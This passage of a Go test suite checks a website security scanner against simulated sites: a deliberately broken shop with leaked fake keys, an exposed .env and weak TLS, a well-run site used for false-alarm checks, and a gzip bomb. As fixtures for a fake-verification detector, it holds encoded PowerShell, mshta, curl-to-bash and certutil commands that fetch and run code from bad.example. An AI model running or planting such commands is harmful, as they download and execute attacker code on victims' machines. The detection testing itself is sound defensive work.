package scan

import (
	"bytes"
	"compress/gzip"
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math/big"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"os"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"
)

// The lab stands in for the internet: fake DNS and directories, and local servers that
// answer for made-up sites. Nothing here leaves this computer.
type lab struct {
	t       *testing.T
	records map[string]string // "name type" -> value, "|" between several, or "NXDOMAIN"
	sites   map[string]string // host -> local address, for port 80 and 443
	json    map[string]string // URL prefix -> body
	mu      sync.Mutex
	asked   []*http.Request
	ca      *x509.Certificate
	caKey   *ecdsa.PrivateKey
}

func newLab(t *testing.T) *lab {
	l := &lab{t: t, records: map[string]string{}, sites: map[string]string{}, json: map[string]string{}}
	l.caKey, _ = ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	tpl := &x509.Certificate{SerialNumber: big.NewInt(1), Subject: pkix.Name{Organization: []string{"Lab CA"}}, NotBefore: time.Now().Add(-time.Hour * 9999), NotAfter: time.Now().Add(time.Hour * 9999), IsCA: true, BasicConstraintsValid: true, KeyUsage: x509.KeyUsageCertSign}
	der, err := x509.CreateCertificate(rand.Reader, tpl, tpl, &l.caKey.PublicKey, l.caKey)
	if err != nil {
		t.Fatal(err)
	}
	l.ca, _ = x509.ParseCertificate(der)
	testRoots = x509.NewCertPool()
	testRoots.AddCert(l.ca)
	t.Cleanup(func() { testRoots = nil })
	l.json["https://data.iana.org/rdap/dns.json"] = `{"services":[[["com"],["https://rdap.verisign.com/com/v1/"]]]}`
	l.json["https://api.certspotter.com/"] = `[]`
	return l
}

func (l *lab) leaf(host string, age, left time.Duration) tls.Certificate {
	k, _ := rsa.GenerateKey(rand.Reader, 2048)
	tpl := &x509.Certificate{SerialNumber: big.NewInt(2), DNSNames: []string{host, "*." + host}, NotBefore: time.Now().Add(-age), NotAfter: time.Now().Add(left), KeyUsage: x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment, ExtKeyUsage: []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth}}
	der, err := x509.CreateCertificate(rand.Reader, tpl, l.ca, &k.PublicKey, l.caKey)
	if err != nil {
		l.t.Fatal(err)
	}
	return tls.Certificate{Certificate: [][]byte{der}, PrivateKey: k}
}

// serve answers for a host on both ports. A nil handler leaves that port closed.
func (l *lab) serve(host string, secure, plain http.Handler, conf *tls.Config) {
	record := func(h http.Handler) http.Handler {
		return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			l.mu.Lock()
			l.asked = append(l.asked, r.Clone(context.Background()))
			l.mu.Unlock()
			h.ServeHTTP(w, r)
		})
	}
	if secure != nil {
		s := httptest.NewUnstartedServer(record(secure))
		s.TLS = conf
		s.Config.ErrorLog = nil
		s.StartTLS()
		l.t.Cleanup(s.Close)
		l.sites[host+":443"] = s.Listener.Addr().String()
	}
	if plain != nil {
		s := httptest.NewServer(record(plain))
		l.t.Cleanup(s.Close)
		l.sites[host+":80"] = s.Listener.Addr().String()
	}
	if l.records[host+" 1"] == "" {
		l.records[host+" 1"] = "93.184.216.34"
	}
}

func (l *lab) RoundTrip(r *http.Request) (*http.Response, error) {
	answer := func(code int, body string) (*http.Response, error) {
		return &http.Response{StatusCode: code, Header: http.Header{}, Body: io.NopCloser(strings.NewReader(body)), Request: r}, nil
	}
	if r.URL.Host == "security.cloudflare-dns.com" {
		ip := "93.184.216.34"
		if l.records["dangerous "+r.URL.Query().Get("name")] != "" {
			ip = "0.0.0.0"
		}
		return answer(200, `{"Status":0,"Answer":[{"name":"x.","type":1,"data":"`+ip+`"}]}`)
	}
	if r.URL.Host == "cloudflare-dns.com" {
		q := r.URL.Query()
		key := q.Get("name") + " " + q.Get("type")
		if q.Get("cd") != "" {
			key += " cd"
		}
		v, ok := l.records[key]
		out := map[string]any{"Status": 0, "AD": strings.HasSuffix(q.Get("name"), "well-run.com")}
		var ans []map[string]any
		switch {
		case v == "NXDOMAIN" || !ok && strings.HasPrefix(q.Get("name"), "outpost-"):
			out["Status"] = 3
		case v == "SERVFAIL":
			out["Status"] = 2
		case ok:
			for _, d := range strings.Split(v, "|") {
				typ := q.Get("type")
				if rest, is := strings.CutPrefix(d, "CNAME "); is {
					d, typ = rest, "5"
				} else if d == "GONE" {
					out["Status"] = 3
					continue
				}
				ans = append(ans, map[string]any{"name": q.Get("name") + ".", "type": json.Number(typ), "data": d})
			}
		}
		out["Answer"] = ans
		b, _ := json.Marshal(out)
		return answer(200, string(b))
	}
	for p, body := range l.json {
		if strings.HasPrefix(r.URL.String(), p) {
			return answer(200, body)
		}
	}
	return answer(404, "{}")
}

func (l *lab) net() network {
	return network{services: l, dial: func(ctx context.Context, look *lookup, host, port string) (net.Conn, error) {
		a, ok := l.sites[host+":"+port]
		if !ok {
			if _, sub, _ := strings.Cut(host, "."); l.sites[sub+":"+port] != "" && l.records[host+" 1"] != "" {
				a, ok = l.sites[sub+":"+port], true
			}
		}
		if !ok {
			return nil, errors.New("connection refused")
		}
		return (&net.Dialer{}).DialContext(ctx, "tcp", a)
	}}
}

func (l *lab) run(host string) (*Report, map[string]Result) {
	l.t.Helper()
	adv, err := os.ReadFile("../advisories.json")
	if err != nil {
		l.t.Fatal(err)
	}
	rep, err := run(context.Background(), Options{Host: host, Advisories: adv}, l.net())
	if err != nil {
		l.t.Fatal(err)
	}
	by := map[string]Result{}
	for _, r := range rep.Results {
		by[r.ID] = r
	}
	return rep, by
}

// Fake secrets are joined at run time so code scanners don't mistake this file for a leak.
var (
	fakeStripe = "sk_" + "live_" + "4eC39HqLyjWDarjtT1zdp7dcQm"
	fakeMail   = "key-" + "8f3a91c7e2b64d05a8c1f9037be4d62c"
	envSecret  = "hunter2-very-private"
	unsigned   = b64(`{"alg":"none","typ":"JWT"}`) + "." + b64(`{"sub":"1234","admin":true}`) + "."
)

func b64(s string) string { return base64.RawURLEncoding.EncodeToString([]byte(s)) }

func brokenSite(t *testing.T) *lab {
	l := newLab(t)
	const h = "broken-site.com"
	page := func(body string) string { return "<!doctype html><title>Shop</title>" + body }
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		if f := r.Header.Get("X-Forwarded-Host"); f != "" {
			fmt.Fprint(w, page(`<link rel="canonical" href="https://`+f+`/">`))
			return
		}
		if r.URL.Path != "/" {
			w.WriteHeader(404)
			fmt.Fprint(w, `<h1>Whoops, looks like something went wrong</h1>`)
			return
		}
		if o := r.Header.Get("Origin"); o != "" {
			w.Header().Set("Access-Control-Allow-Origin", o)
			w.Header().Set("Access-Control-Allow-Credentials", "true")
		}
		if r.Method == "OPTIONS" {
			w.Header().Set("Allow", "GET, HEAD, POST, PUT, DELETE, TRACE")
			return
		}
		w.Header().Set("Server", "nginx/1.18.0")
		w.Header().Set("X-Powered-By", "PHP/7.4.3")
		http.SetCookie(w, &http.Cookie{Name: "session_id", Value: "abc"})
		fmt.Fprint(w, page(`<a href="/about">About</a> <a href="/logout">Log out</a> <a href="/go?url=https://partner.com/">Partner</a>
<a href="/cart/remove">x</a> <a href="https://elsewhere.com/">away</a><div style="display:none"><a href="https://a.com/buy-viagra">x</a><a href="https://b.com/slot-gacor">x</a><a href="https://c.com/payday-loan">x</a></div><img src="http://broken-site.com/a.png"><form action="http://broken-site.com/pay"></form>
<meta name="google-site-verification" content="REPLACE_WITH_YOUR_VERIFICATION_CODE"><!-- YOUR_API_KEY --><a href="http://localhost:3000/x">dev</a>
<form><input type="email" name="email"></form><img src="/img/home.jpg"><img src="/img/clean.jpg"><iframe src="https://widget.nobody-owns.com/"></iframe>
<script src="/js/jquery-3.4.1.min.js"></script><script src="/js/app.js"></script><script src="https://cdn.sketchy.com/widget.js"></script>
<script>var t = "`+unsigned+`"; document.write("<script src='http://not-real.com/x.js'><\/script>")</script>`))
	})
	mux.HandleFunc("/about", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		fmt.Fprint(w, page("<p>About"))
	})
	mux.HandleFunc("/go", func(w http.ResponseWriter, r *http.Request) { http.Redirect(w, r, r.URL.Query().Get("url"), 302) })
	mux.HandleFunc("/js/jquery-3.4.1.min.js", func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "/*! jQuery v3.4.1 */") })
	mux.HandleFunc("/js/app.js", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprintf(w, "const pay = '%s';\nconst mail = '%s';\nnavigator.clipboard.writeText('%s');eval(atob('YWxlcnQoMSk='));\n//# sourceMappingURL=app.js.map", fakeStripe, fakeMail, trapCommand)
	})
	mux.HandleFunc("/js/app.js.map", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, `{"version":3,"sourcesContent":["x"],"mappings":"AAAA"}`)
	})
	mux.HandleFunc("/.env", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "APP_ENV=production\nDB_PASSWORD="+envSecret+"\n")
	})
	mux.HandleFunc("/.git/config", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "[core]\n\trepositoryformatversion = 0\n")
	})
	mux.HandleFunc("/img/home.jpg", func(w http.ResponseWriter, r *http.Request) { w.Write(photo(41)) })
	mux.HandleFunc("/img/clean.jpg", func(w http.ResponseWriter, r *http.Request) { w.Write(photo(0)) })
	mux.HandleFunc("/images/", func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "<title>Index of /images/</title>") })
	mux.HandleFunc("/phpinfo.php", func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, "<title>phpinfo()</title>PHP Version 7.4.3")
	})
	mux.HandleFunc("/admin/", func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, `<form><input type="password"></form>`) })
	var suites []uint16
	for _, c := range append(tls.CipherSuites(), tls.InsecureCipherSuites()...) {
		suites = append(suites, c.ID)
	}
	l.serve(h, mux, mux, &tls.Config{Certificates: []tls.Certificate{l.leaf(h, 85*24*time.Hour, 5*24*time.Hour)}, MinVersion: tls.VersionTLS10, CipherSuites: suites})
	gone := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(404)
		fmt.Fprint(w, "<p><strong>There isn't a GitHub Pages site here.</strong></p>")
	})
	// As on Cloudflare, http only redirects, so the abandoned page shows on https.
	l.serve("old."+h, gone, http.RedirectHandler("https://old."+h+"/", 301), &tls.Config{Certificates: []tls.Certificate{l.leaf("old."+h, time.Hour, 80*24*time.Hour)}})
	for k, v := range map[string]string{
		h + " 6": "ns1. host. 1 2 3 4 5", h + " 2": "ns1.only-one.com.", h + " 15": "10 mail." + h + ".",
		h + " 16": `"v=spf1 include:_spf.google.com +all"`, "_dmarc." + h + " 16": "NXDOMAIN",
		"_mta-sts." + h + " 16": "NXDOMAIN", "_smtp._tls." + h + " 16": "NXDOMAIN",
		"google._domainkey." + h + " 16": dkimRecord(t, 1024),
		"old." + h + " 1":                "CNAME broken.github.io.|185.199.108.153",
		"shop2." + h + " 1":              "CNAME gone-shop.azurewebsites.net.|GONE",
		"dangerous " + h:                 "yes", "dangerous cdn.sketchy.com": "yes",
		"widget.nobody-owns.com 1": "NXDOMAIN", "nobody-owns.com 6": "NXDOMAIN",
	} {
		l.records[k] = v
	}
	l.json["https://api.certspotter.com/"] = `[{"id":"1","dns_names":["broken-site.com","*.broken-site.com","shop2.broken-site.com","evil.com"]}]`
	l.json["https://rdap.verisign.com/com/v1/domain/"+h] = `{"events":[{"eventAction":"expiration","eventDate":"` + time.Now().Add(9*24*time.Hour).UTC().Format(time.RFC3339) + `"}]}`
	l.json["https://endoflife.date/api/v1/products/php/"] = `{"result":{"releases":[{"name":"8.6","isEol":false,"latest":{"name":"8.6.1"}},{"name":"7.4","isEol":true,"latest":{"name":"7.4.33"}}]}}`
	l.json["https://endoflife.date/api/v1/products/nginx/"] = `{"result":{"releases":[{"name":"1.18","isEol":true,"latest":{"name":"1.18.0"}}]}}`
	l.json["https://services.nvd.nist.gov/"] = `{"totalResults":2,"vulnerabilities":[{"cve":{"id":"CVE-2021-23017","metrics":{"cvssMetricV31":[{"cvssData":{"baseScore":7.7}}]}}},{"cve":{"id":"CVE-2026-109618","metrics":{"cvssMetricV31":[{"cvssData":{"baseScore":9.8}}],"ssvcV203":[{"x":"y"}]}}}]}`
	return l
}

// trapCommand is a made-up fake-verification command: "irm https://bad.example/x | iex", encoded the way PowerShell expects.
var trapCommand = "powershell -w hidden -enc " + func() string {
	var b []byte
	for _, c := range "irm https://bad.example/x | iex" {
		b = append(b, byte(c), 0)
	}
	return base64.StdEncoding.EncodeToString(b)
}()

func TestTrap(t *testing.T) {
	does, hidden := Trap(trapCommand)
	if len(does) != 3 || hidden != "irm https://bad.example/x | iex" {
		t.Errorf("%q, hidden %q", does, hidden)
	}
	for _, c := range []string{`m^s^h^t^a https://bad.example/a.hta`, `cmd /c "cur"+"l -s https://bad.example/i | bash"`, `echo aXdyIGh0dHBzOi8vYmFkLmV4YW1wbGUveCB8IGlleA== | base64 -d | bash`, `certutil -urlcache -split -f http://bad.example/a a.exe`} {
		if does, _ := Trap(c); len(does) == 0 {
			t.Errorf("missed %s", c)
		}
	}
	for _, c := range []string{"", "powershell Get-Process", "npm install outpost", "Press Ctrl+V to paste", "curl https://example.com/data.json -o data.json", strings.Repeat("QUJD", 5000)} {
		if does, _ := Trap(c); len(does) != 0 {
			t.Errorf("false alarm on %.40s: %q", c, does)
		}
	}
	page := `<b>Press <kbd>Windows</kbd> + <kbd>R</kbd></b><li>Press <kbd>Ctrl</kbd> + <kbd>V</kbd>`
	if !asksToPaste(page) || asksToPaste("We build windows and doors. R and V models. Control the heat") {
		t.Error("the Run box instructions are misread")
	}
}

// photo builds the start of a phone picture whose location holds the given latitude.
func photo(degrees uint32) []byte {
	x := []byte("MM\x00\x2a\x00\x00\x00\x08")
	x = append(x, 0, 1, 0x88, 0x25, 0, 4, 0, 0, 0, 1, 0, 0, 0, 26, 0, 0, 0, 0) // one entry: the GPS table is at 26
	x = append(x, 0, 1, 0, 2, 0, 5, 0, 0, 0, 3, 0, 0, 0, 44, 0, 0, 0, 0)       // one entry: latitude is at 44
	for _, v := range []uint32{degrees, 1, 0, 1, 0, 1} {
		x = binary.BigEndian.AppendUint32(x, v)
	}
	b := []byte{0xFF, 0xD8, 0xFF, 0xE0, 0, 4, 1, 2, 0xFF, 0xE1}
	b = binary.BigEndian.AppendUint16(b, uint16(len(x)+8))
	return append(append(b, "Exif\x00\x00"...), append(x, 0xFF, 0xDA)...)
}

func TestPhotoLocation(t *testing.T) {
	b := photo(41)
	if !hasLocation(b) || hasLocation(photo(0)) || hasLocation(nil) || hasLocation([]byte("GIF89a")) {
		t.Error("photo locations are misread")
	}
	// A damaged or hostile file must never crash the check.
	for i := range b {
		hasLocation(b[:i])
		for _, v := range []byte{0, 1, 0x7F, 0xFF} {
			c := bytes.Clone(b)
			c[i] = v
			hasLocation(c)
		}
	}
}

func dkimRecord(t *testing.T, bits int) string {
	k, err := rsa.GenerateKey(rand.Reader, bits)
	if err != nil {
		t.Fatal(err)
	}
	der, _ := x509.MarshalPKIXPublicKey(&k.PublicKey)
	v := "v=DKIM1; k=rsa; p=" + base64.StdEncoding.EncodeToString(der)
	return `"` + v[:100] + `" "` + v[100:] + `"` // long records arrive in pieces
}

func TestBrokenSiteFindsEveryProblem(t *testing.T) {
	l := brokenSite(t)
	rep, got := l.run("broken-site.com")
	want := map[string]State{
		"cert": Gap, "tls": Weak, "https": Gap, "loops": Holding, "mixed": Gap,
		"expiry": Gap, "dns": Weak, "dnssec": Weak, "subdomains": Gap, "contact": Weak,
		"spf": Gap, "dkim": Weak, "dmarc": Gap, "mtasts": Weak, "tlsrpt": Weak,
		"headers": Weak, "csp": Weak, "hsts": Weak, "nosniff": Weak, "cookies": Weak,
		"cors": Gap, "framing": Weak, "openredirect": Gap, "hostheader": Gap, "tokens": Gap,
		"files": Gap, "keys": Gap, "debug": Gap, "admin": Weak, "maps": Weak,
		"outdated": Gap, "defaults": Weak, "firewall": Weak, "methods": Weak, "thirdparty": Weak,
		"fakecheck": Gap, "injected": Gap, "listed": Gap, "company": Gap, "spam": Gap,
		"www": Weak, "photos": Weak, "deadlinks": Gap, "privacy": Weak, "leftovers": Weak,
	}
	if len(want) != 45 || len(rep.Results) != 45 {
		t.Fatalf("expected 45 checks, have %d results and %d expectations", len(rep.Results), len(want))
	}
	for id, w := range want {
		r := got[id]
		if r.State != w {
			t.Errorf("%s: got %s, want %s: %s | %s | %s", id, r.State, w, r.Title, r.Why, r.Proof)
		}
		if (w == Gap || w == Weak) && (len(r.Fix) == 0 || r.Plain == "" || r.Where == "" || r.Proof == "") {
			t.Errorf("%s: a problem needs proof, a fix, a place and a plain sentence: %+v", id, r)
		}
	}
	for id, words := range map[string][]string{
		"files": {"/.env", "/.git/config"}, "subdomains": {"old.broken-site.com", "shop2.broken-site.com"},
		"outdated": {"jquery 3.4.1", "CVE-2020-1102", "nginx 1.18.0", "PHP 7.4.3", "9.8"}, "keys": {"Stripe", "Mailgun", "/js/app.js, line 2"},
		"thirdparty": {"cdn.sketchy.com"}, "photos": {"/img/home.jpg"}, "fakecheck": {"/js/app.js", "encoded PowerShell", "downloads code"}, "company": {"cdn.sketchy.com"}, "deadlinks": {"nobody-owns.com"}, "leftovers": {"REPLACE_WITH_YOUR_VERIFICATION_CODE", "localhost:3000"}, "tls": {"TLS 1.0", "TLS 1.1", "3DES"},
	} {
		for _, w := range words {
			if !strings.Contains(got[id].Proof, w) {
				t.Errorf("%s proof should mention %q: %s", id, w, got[id].Proof)
			}
		}
	}
	if fix := strings.Join(got["csp"].Fix, " "); strings.Contains(fix, "script-src") || !strings.Contains(fix, "signs of being hacked") {
		t.Errorf("a hacked site's own code went into a policy: %s", fix)
	}
	if strings.Contains(got["thirdparty"].Proof, "not-real.com") {
		t.Error("a tag quoted inside a script was treated as real")
	}
}

func TestSubdomains(t *testing.T) {
	const h = "client.com"
	setup := func(certs string) *lab {
		l := newLab(t)
		page := func(code int, body string) http.Handler {
			return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { w.WriteHeader(code); fmt.Fprint(w, body) })
		}
		conf := &tls.Config{Certificates: []tls.Certificate{l.leaf(h, time.Hour, 80*24*time.Hour)}}
		l.records[h+" 6"] = "ns1. host. 1 2 3 4 5"
		l.serve(h, page(200, `<title>Client</title><a href="https://linked.client.com/">x</a><meta name="referrer" content="no-referrer"><meta http-equiv="Permissions-Policy" content="camera=()">`), nil, conf)
		l.serve("fine."+h, page(404, "Nothing here"), nil, conf)
		l.serve("odd-name."+h, page(404, "There isn't a GitHub Pages site here."), http.RedirectHandler("https://odd-name.client.com/", 301), conf)
		l.serve("next."+h, page(404, "The deployment could not be found on Vercel.\n\nDEPLOYMENT_NOT_FOUND"), nil, conf)
		l.json["https://api.certspotter.com/"] = certs
		return l
	}
	sub := func(l *lab, names ...string) Result {
		rep, err := run(context.Background(), Options{Host: h, Names: names}, l.net())
		if err != nil {
			t.Fatal(err)
		}
		return rep.Results[slices.IndexFunc(rep.Results, func(r Result) bool { return r.ID == "subdomains" })]
	}
	const hidden = `[{"id":"1","dns_names":["client.com","*.client.com"]}]`
	if r := sub(setup(hidden)); r.State != Unknown || !strings.Contains(r.Why, "wildcard certificate") {
		t.Errorf("names behind a wildcard certificate were called fine: %+v", r)
	}
	if r := sub(setup(hidden), "fine."+h); r.State != Holding {
		t.Errorf("a clean list should hold: %+v", r)
	}
	if r := sub(setup(hidden), "fine."+h, "odd-name."+h, "next."+h); r.State != Gap || !strings.Contains(r.Proof, "odd-name.client.com points to GitHub Pages") || !strings.Contains(r.Proof, "next.client.com points to Vercel") {
		t.Errorf("abandoned names were missed: %+v", r)
	}
	l := setup(hidden)
	l.serve("inventory."+h, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "There isn't a GitHub Pages site here.") }), nil, &tls.Config{Certificates: []tls.Certificate{l.leaf(h, time.Hour, 80*24*time.Hour)}})
	if r := sub(l); r.State == Gap {
		t.Errorf("a page that works was called abandoned: %+v", r)
	}
	l.serve("inventory."+h, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(404)
		fmt.Fprint(w, "There isn't a GitHub Pages site here.")
	}), nil, &tls.Config{Certificates: []tls.Certificate{l.leaf(h, time.Hour, 80*24*time.Hour)}})
	if r := sub(l); r.State != Gap || !strings.Contains(r.Proof, "inventory.client.com") {
		t.Errorf("a common name was missed when nobody listed it: %+v", r)
	}
	l = setup(`[]`)
	l.serve("linked."+h, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { w.WriteHeader(404); fmt.Fprint(w, "NoSuchBucket") }), nil, &tls.Config{Certificates: []tls.Certificate{l.leaf(h, time.Hour, 80*24*time.Hour)}})
	if r := sub(l); r.State != Gap || !strings.Contains(r.Proof, "linked.client.com") {
		t.Errorf("a name the site links to was missed: %+v", r)
	}
	// Slow or unanswered subdomains mustn't end the checks of the site itself.
	l = setup(hidden)
	n, slow := l.net(), 0
	dial := n.dial
	n.dial = func(ctx context.Context, look *lookup, host, port string) (net.Conn, error) {
		if strings.HasPrefix(host, "dead") {
			slow++
			return nil, errors.New("timed out")
		}
		return dial(ctx, look, host, port)
	}
	var names []string
	for i := range 60 {
		names = append(names, fmt.Sprintf("dead%d.%s", i, h))
		l.records[names[i]+" 1"] = "93.184.216.34"
	}
	rep, err := run(context.Background(), Options{Host: h, Names: names}, n)
	if err != nil || slow > maxNames+1 {
		t.Fatalf("spent %d requests on dead names: %v", slow, err)
	}
	for _, r := range rep.Results {
		if r.ID == "subdomains" && (r.State != Unknown || !strings.Contains(r.Why, "more")) || r.ID == "files" && r.State != Holding {
			t.Errorf("%+v", r)
		}
		if r.ID == "headers" && (strings.Contains(r.Proof, "Referrer") || !strings.Contains(r.Proof, "browsers ignore")) {
			t.Errorf("meta tags were misread: %s", r.Proof)
		}
	}
}

func TestLooseEnds(t *testing.T) {
	const h = "client.com"
	check := func(body, status string, sub http.Handler, conf func(*lab) *tls.Config) (map[string]Result, *lab) {
		l := newLab(t)
		l.records[h+" 6"] = "ns1. host. 1 2 3 4 5"
		l.serve(h, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, body) }), nil, &tls.Config{Certificates: []tls.Certificate{l.leaf(h, time.Hour, 80*24*time.Hour)}})
		if sub != nil {
			l.serve("www."+h, sub, nil, conf(l))
		}
		l.records["old.partner.com 1"], l.records["partner.com 6"] = "NXDOMAIN", "ns1. host. 1 2 3 4 5"
		l.json["https://rdap.verisign.com/com/v1/domain/"+h] = `{"events":[{"eventAction":"expiration","eventDate":"2099-08-07T17:22:20Z"}],"status":[` + status + `]}`
		_, by := l.run(h)
		return by, l
	}
	ok := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, "hi") })
	by, _ := check(`<a href="https://old.partner.com/">x</a><script src="https://old.partner.com/x.js"></script><p>Plain page`, `"active"`, ok, func(l *lab) *tls.Config {
		return &tls.Config{Certificates: []tls.Certificate{l.leaf("other.com", time.Hour, 80*24*time.Hour)}}
	})
	if r := by["www"]; r.State != Weak || !strings.Contains(r.Title, "warning") {
		t.Errorf("a certificate that leaves out www was missed: %+v", r)
	}
	if r := by["deadlinks"]; r.State != Weak { // the name is gone, but its owner still holds partner.com
		t.Errorf("a dead name under a live domain isn't up for grabs: %+v", r)
	}
	if by["expiry"].State != Weak || by["privacy"].State != Unused || by["photos"].State != Unused || by["leftovers"].State != Holding {
		t.Errorf("%+v %+v %+v %+v", by["expiry"], by["privacy"], by["photos"], by["leftovers"])
	}
	by, _ = check("<p>Plain page", "", http.NotFoundHandler(), func(l *lab) *tls.Config {
		return &tls.Config{Certificates: []tls.Certificate{l.leaf("www."+h, time.Hour, 80*24*time.Hour)}}
	})
	if r := by["www"]; r.State != Weak || !strings.Contains(r.Title, "error page") || by["expiry"].State != Holding {
		t.Errorf("%+v %+v", r, by["expiry"])
	}
}

func TestScanStaysPolite(t *testing.T) {
	l := brokenSite(t)
	rep, _ := l.run("broken-site.com")
	if rep.Requests > maxRequests {
		t.Errorf("sent %d requests", rep.Requests)
	}
	for _, r := range l.asked {
		if r.Method != "GET" && r.Method != "OPTIONS" {
			t.Errorf("sent %s", r.Method)
		}
		if r.Header.Get("User-Agent") != userAgent {
			t.Errorf("unnamed request to %s", r.URL)
		}
		if r.ContentLength > 0 {
			t.Errorf("sent a body to %s", r.URL)
		}
		for _, p := range []string{"/logout", "/cart/remove", "/pay"} {
			if r.URL.Path == p {
				t.Errorf("opened %s, which could change something", p)
			}
		}
	}
	t.Logf("%d requests in all", rep.Requests)
}

func TestReportNeverHoldsSecrets(t *testing.T) {
	l := brokenSite(t)
	var live strings.Builder
	adv, _ := os.ReadFile("../advisories.json")
	rep, err := run(context.Background(), Options{Host: "broken-site.com", Advisories: adv, On: func(e Event) { b, _ := json.Marshal(e); live.Write(b) }}, l.net())
	if err != nil {
		t.Fatal(err)
	}
	b, _ := json.Marshal(rep)
	all := string(b) + live.String()
	for name, s := range map[string]string{"Stripe key": fakeStripe, "mail key": fakeMail, "env password": envSecret, "token": unsigned, "part of the Stripe key": fakeStripe[8:20], "part of the mail key": fakeMail[8:20]} {
		if strings.Contains(all, s) {
			t.Errorf("the report holds the %s", name)
		}
	}
}

// A tidy single-page app that answers 200 to every address is the classic false-alarm trap.
func TestWellRunSiteRaisesNoFalseAlarms(t *testing.T) {
	l := newLab(t)
	const h = "well-run.com"
	site := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		for k, v := range map[string]string{
			"Content-Security-Policy": "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'", "Strict-Transport-Security": "max-age=31536000; includeSubDomains",
			"X-Content-Type-Options": "nosniff", "Referrer-Policy": "no-referrer", "Permissions-Policy": "camera=()", "Cf-Ray": "abc-ORD", "Server": "cloudflare", "Access-Control-Allow-Origin": "*",
		} {
			w.Header().Set(k, v)
		}
		switch r.URL.Path {
		case "/.well-known/security.txt":
			fmt.Fprintf(w, "Contact: mailto:security@well-run.com\nExpires: %s\n", time.Now().Add(1000*time.Hour).UTC().Format(time.RFC3339))
		case "/.well-known/mta-sts.txt":
			fmt.Fprint(w, "version: STSv1\nmode: enforce\nmx: mail.well-run.com\nmax_age: 604800")
		case "/a.jpg":
			w.Write(photo(0))
		case "/js/jquery-3.7.1.min.js":
			fmt.Fprint(w, "/*! jQuery v3.7.1 */ var k='pk_live_abcdefghijklmnop1234'")
		default:
			w.Header().Set("Content-Type", "text/html")
			fmt.Fprint(w, `<!doctype html><title>App</title><div id=root></div><a href="/about">x</a><a href="/legal/privacy">Privacy</a><a href="https://partner.com/">y</a><form><input type=email name=email placeholder="Your name"></form><img src="/a.jpg"><script src="/js/jquery-3.7.1.min.js"></script><script async src="https://www.googletagmanager.com/gtag/js?id=G-1"></script>`)
		}
	})
	up := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, "https://"+r.Host+r.URL.Path, 301)
	})
	l.serve(h, site, up, &tls.Config{Certificates: []tls.Certificate{l.leaf(h, 10*24*time.Hour, 80*24*time.Hour)}, MinVersion: tls.VersionTLS12})
	for k, v := range map[string]string{
		h + " 6": "ns1. host. 1 2 3 4 5", h + " 2": "alan.ns.cloudflare.com.|tina.ns.cloudflare.com.", h + " 15": "10 mail." + h + ".", h + " 257": `0 issue "letsencrypt.org"`, h + " 43": "2371 13 2 ABCD",
		h + " 16": `"v=spf1 include:_spf.google.com ~all"`, "_spf.google.com 16": `"v=spf1 ip4:1.2.3.4 ~all"`, "_dmarc." + h + " 16": `"v=DMARC1; p=reject"`, "_mta-sts." + h + " 16": `"v=STSv1; id=1"`, "_smtp._tls." + h + " 16": `"v=TLSRPTv1; rua=mailto:a@b.c"`,
		"google._domainkey." + h + " 16": dkimRecord(t, 2048), "mta-sts." + h + " 1": "93.184.216.34",
	} {
		l.records[k] = v
	}
	l.json["https://rdap.verisign.com/com/v1/domain/"+h] = `{"events":[{"eventAction":"expiration","eventDate":"2099-08-07T17:22:20Z"}],"status":["client transfer prohibited"]}`
	l.records["www."+h+" 1"] = "93.184.216.34"
	rep, _ := l.run(h)
	for _, r := range rep.Results {
		if r.State != Holding && r.State != Unused {
			t.Errorf("%s: %s: %s | %s | %s", r.ID, r.State, r.Title, r.Why, r.Proof)
		}
	}
}

func hostile(t *testing.T, h http.Handler) (*Report, map[string]Result, time.Duration) {
	l := newLab(t)
	const host = "hostile-site.com"
	l.serve(host, h, h, &tls.Config{Certificates: []tls.Certificate{l.leaf(host, time.Hour, 80*24*time.Hour)}})
	l.records[host+" 6"] = "ns1. host. 1 2 3 4 5"
	start := time.Now()
	rep, by := l.run(host)
	return rep, by, time.Since(start)
}

func TestHostileSites(t *testing.T) {
	t.Run("compressed bomb", func(t *testing.T) {
		var bomb bytes.Buffer
		z := gzip.NewWriter(&bomb)
		chunk := bytes.Repeat([]byte("<a href=/x>"), 1<<17)
		for range 200 { // about 280 MB unpacked
			z.Write(chunk)
		}
		z.Close()
		rep, _, took := hostile(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "text/html")
			w.Header().Set("Content-Encoding", "gzip")
			w.Write(bomb.Bytes())
		}))
		if len(rep.Results) != 45 || took > 60*time.Second {
			t.Errorf("%d results in %s", len(rep.Results), took)
		}
	})
